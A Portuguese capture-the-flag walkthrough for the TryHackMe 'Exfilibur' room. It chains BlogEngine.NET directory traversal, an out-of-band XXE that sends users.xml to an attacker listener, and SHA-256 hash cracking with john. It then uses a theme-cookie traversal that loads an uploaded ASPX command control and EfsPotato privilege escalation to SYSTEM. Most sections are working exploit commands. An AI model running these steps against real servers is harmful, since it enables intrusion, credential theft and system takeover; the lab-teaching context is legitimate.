# Exfilibur

Sala: [Exfilibur](https://tryhackme.com/room/exfilibur) · Categoria: Challenge · Dificuldade: Hard

## Preparação: descobrir o blog e obter acesso

Inicie a **Lab Machine** e conecte sua Kali à VPN. A AttackBox não é necessária. Nesta sala, as portas 80 (IIS) e 3389 (RDP) respondem, mas a raiz do site retorna 403. O blog fica em `/blog/`. Os comandos abaixo pressupõem execução a partir da pasta deste guia:

```bash
IP='<IP_DA_LAB_MACHINE>'
VPN_IP='<IP_DA_SUA_VPN>'
CURL=(curl --interface eth0) # Kali em WSL usando a VPN do Windows
nmap -Pn -sT -sV -p80,3389 "$IP"
"${CURL[@]}" -fsS "http://$IP/blog/" | grep -i 'BlogEngine.NET'
```

Se a VPN roda diretamente na Kali, defina `CURL=(curl)`. O rodapé do blog mostra a versão 3.3.7.0. O File Manager dessa versão aceita travessia de diretórios no parâmetro `path`. Liste `App_Data` e confirme a presença de `users.xml`:

```bash
"${CURL[@]}" -fsS \
  "http://$IP/blog/api/filemanager?path=%2F..%2F..%2FApp_Data%2F" \
  | python3 -c 'import json,sys; print("\n".join(x["Name"] for x in json.load(sys.stdin)))'
```

Essa listagem não entrega o conteúdo do XML. Para lê-lo, use a importação APML de `/blog/syndication.axd`, que processa entidades externas. O [listener XXE em PowerShell](scripts/exfilibur_xxe_listener.ps1) gera `oob.xml` e a DTD sob demanda e mostra as requisições de retorno. Quando a VPN roda no Windows, inicie-o em um PowerShell separado, usando **o IP da VPN**:

```powershell
.\scripts\exfilibur_xxe_listener.ps1 `
  -BindAddress '<IP_DA_SUA_VPN>' -Port 18084 `
  -TargetFile 'C:/Windows/win.ini'
```

Na Kali, dispare a importação e confira no listener as requisições `/oob.xml`, `/exfil.dtd` e `/collect?d=...`. O último caminho deve conter dados de `win.ini`, comprovando a leitura e o retorno na porta escolhida:

```bash
"${CURL[@]}" -sS -G --data-urlencode \
  "apml=http://$VPN_IP:18084/oob.xml?run=teste1" \
  "http://$IP/blog/syndication.axd" -o /dev/null
```

Interrompa o listener com Ctrl+C e reinicie-o com `-TargetFile 'C:/inetpub/wwwroot/blog/App_Data/users.xml'`. Repita a chamada mudando `run=teste1` para `run=usuarios1`. Copie a linha `GET /collect?d=... HTTP/1.1` recebida; o valor está codificado como URL. **Use `unquote`, não `unquote_plus`**, para preservar os sinais `+` presentes nos hashes Base64:

```bash
read -r -p 'Cole a linha GET /collect?d=...: ' CALLBACK
export CALLBACK
python3 - <<'PY'
import base64
import os
from pathlib import Path
from urllib.parse import unquote
from xml.etree import ElementTree

encoded = os.environ["CALLBACK"].split("?d=", 1)[1].split(" HTTP/", 1)[0]
root = ElementTree.fromstring(unquote(encoded))
for user in root.findall("User"):
    name = user.findtext("UserName")
    password = user.findtext("Password")
    if not password:
        continue
    digest = base64.b64decode(password).hex()
    print(name, digest)
    if name == "guest":
        Path("guest.sha256").write_text(digest + "\n")
PY
gzip -dc /usr/share/wordlists/rockyou.txt.gz |
  john --stdin --format=raw-sha256 guest.sha256
john --show --format=raw-sha256 guest.sha256
```

O hash de `guest` é SHA-256 sem salt e consta no RockYou. Use a senha recuperada no [auxiliar do blog](scripts/exfilibur_blog.py); ele pede a senha sem mostrá-la na linha de comando. A conta possui direito de ver páginas não publicadas. Liste os rascunhos, copie o ID da página sobre a palavra secreta do Rei Arthur e leia seu conteúdo:

```bash
python3 scripts/exfilibur_blog.py "$IP" login \
  --user guest --cookie guest.cookies
python3 scripts/exfilibur_blog.py "$IP" draft-pages \
  --cookie guest.cookies
PAGE_ID='<ID_DO_RASCUNHO_RELEVANTE>'
python3 scripts/exfilibur_blog.py "$IP" read-page \
  --cookie guest.cookies --id "$PAGE_ID"
```

O rascunho informa a senha da conta `Admin` do BlogEngine. Entre com ela e envie o [controle `PostView.ascx`](scripts/exfilibur_PostView.ascx) pelo File Manager. O arquivo é salvo em `App_Data/files`; o cookie `theme` faz o blog carregar o controle dessa pasta:

```bash
python3 scripts/exfilibur_blog.py "$IP" login \
  --user Admin --cookie admin.cookies
python3 scripts/exfilibur_blog.py "$IP" upload \
  --cookie admin.cookies \
  --file scripts/exfilibur_PostView.ascx --remote-name PostView.ascx
python3 scripts/exfilibur_cmd.py "$IP" 'whoami'
```

O último comando deve retornar `exfilibur\merlin`. O [auxiliar de comandos](scripts/exfilibur_cmd.py) envia `theme=../../App_Data/files/` e extrai a saída marcada pelo controle. O `PostView.ascx` executa apenas uma vez por requisição, mesmo que o blog renderize vários posts.

## Tarefa 1, pergunta 1 - What is the user flag?

Enumere as contas e os privilégios disponíveis pela execução como `merlin`. A conta de usuário da sala aparece na lista, e `SeImpersonatePrivilege` está habilitado:

```bash
python3 scripts/exfilibur_cmd.py "$IP" 'net user'
python3 scripts/exfilibur_cmd.py "$IP" 'whoami /priv'
```

Para ler a área de trabalho protegida sem modificar senhas ou grupos, compile o [EfsPotato](https://github.com/zcgonvh/EfsPotato) do código-fonte na Kali. A versão validada nesta sala corresponde ao commit `0474c9fa732656c95b31d923bec5d845a965c874`. Envie o executável ao laboratório pelo mesmo File Manager:

```bash
git clone https://github.com/zcgonvh/EfsPotato.git
git -C EfsPotato checkout 0474c9fa732656c95b31d923bec5d845a965c874
mcs -out:EfsPotato.exe EfsPotato/EfsPotato.cs
python3 scripts/exfilibur_blog.py "$IP" upload \
  --cookie admin.cookies --file EfsPotato.exe --remote-name EfsPotato.exe
```

Execute um teste restrito de identidade. O resultado criado no diretório de arquivos do blog deve ser `nt authority\system`:

```bash
python3 scripts/exfilibur_cmd.py "$IP" \
  'C:\inetpub\wwwroot\blog\App_Data\files\EfsPotato.exe "cmd /c whoami > C:\inetpub\wwwroot\blog\App_Data\files\system-check.txt"'
python3 scripts/exfilibur_cmd.py "$IP" \
  'type C:\inetpub\wwwroot\blog\App_Data\files\system-check.txt'
```

Liste `C:\Users\kingarthy\Desktop` por esse processo privilegiado para confirmar o nome do arquivo e leia `user.txt` por redirecionamento, depois consulte a cópia pelo auxiliar:

```bash
python3 scripts/exfilibur_cmd.py "$IP" \
  'C:\inetpub\wwwroot\blog\App_Data\files\EfsPotato.exe "cmd /c dir /a C:\Users\kingarthy\Desktop > C:\inetpub\wwwroot\blog\App_Data\files\userdir.txt 2>&1"'
python3 scripts/exfilibur_cmd.py "$IP" \
  'type C:\inetpub\wwwroot\blog\App_Data\files\userdir.txt'
python3 scripts/exfilibur_cmd.py "$IP" \
  'C:\inetpub\wwwroot\blog\App_Data\files\EfsPotato.exe "cmd /c type C:\Users\kingarthy\Desktop\user.txt > C:\inetpub\wwwroot\blog\App_Data\files\exfil-user.out"'
python3 scripts/exfilibur_cmd.py "$IP" \
  'type C:\inetpub\wwwroot\blog\App_Data\files\exfil-user.out'
```

Resposta: `THM{HAC...}`

## Tarefa 1, pergunta 2 - What is the root flag?

Use a mesma elevação, agora para listar `C:\Users\Administrator\Desktop`. Na versão testada, o nome do arquivo contém duas extensões: `root.txt.txt`. Confirme isso na saída antes de lê-lo:

```bash
python3 scripts/exfilibur_cmd.py "$IP" \
  'C:\inetpub\wwwroot\blog\App_Data\files\EfsPotato.exe "cmd /c dir /a C:\Users\Administrator\Desktop > C:\inetpub\wwwroot\blog\App_Data\files\rootdir.txt 2>&1"'
python3 scripts/exfilibur_cmd.py "$IP" \
  'type C:\inetpub\wwwroot\blog\App_Data\files\rootdir.txt'
python3 scripts/exfilibur_cmd.py "$IP" \
  'C:\inetpub\wwwroot\blog\App_Data\files\EfsPotato.exe "cmd /c type C:\Users\Administrator\Desktop\root.txt.txt > C:\inetpub\wwwroot\blog\App_Data\files\exfil-root.out"'
python3 scripts/exfilibur_cmd.py "$IP" \
  'type C:\inetpub\wwwroot\blog\App_Data\files\exfil-root.out'
```

Resposta: `THM{STO...}`

Envie as duas respostas à sala, encerre a Lab Machine e remova os arquivos temporários, principalmente cookies, XML decodificado, hashes, executável e cópias das flags.

## Arquivos auxiliares

| Arquivo | Uso |
| --- | --- |
| [exfilibur_xxe_listener.ps1](scripts/exfilibur_xxe_listener.ps1) | Serve XML e DTD no IP da VPN do Windows e registra o retorno XXE. |
| [exfilibur_blog.py](scripts/exfilibur_blog.py) | Autentica no BlogEngine, lista e lê rascunhos e envia arquivos pelo File Manager. |
| [exfilibur_PostView.ascx](scripts/exfilibur_PostView.ascx) | Controle ASP.NET carregado pelo cookie `theme` para executar comandos na VM. |
| [exfilibur_cmd.py](scripts/exfilibur_cmd.py) | Dispara o controle e mostra a saída de um comando. |
